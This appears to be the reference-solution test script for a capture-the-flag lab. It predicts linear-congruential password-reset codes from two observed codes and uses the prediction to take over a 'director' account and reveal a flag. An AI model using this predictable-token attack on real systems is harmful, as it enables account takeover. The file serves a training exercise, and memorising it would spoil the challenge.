import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.post('/api/reset/request', { user: 'you' });
  await c.post('/api/reset/request', { user: 'you' });
  const [a, b] = (await c.get('/api/mailbox')).json().codes.map(Number);
  const inc = (((b - 4721 * a) % 1000003) + 1000003) % 1000003;
  await c.post('/api/reset/request', { user: 'director' });
  const r = await c.post('/api/reset/confirm', {
    user: 'director',
    code: String((4721 * b + inc) % 1000003).padStart(7, '0'),
  });
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
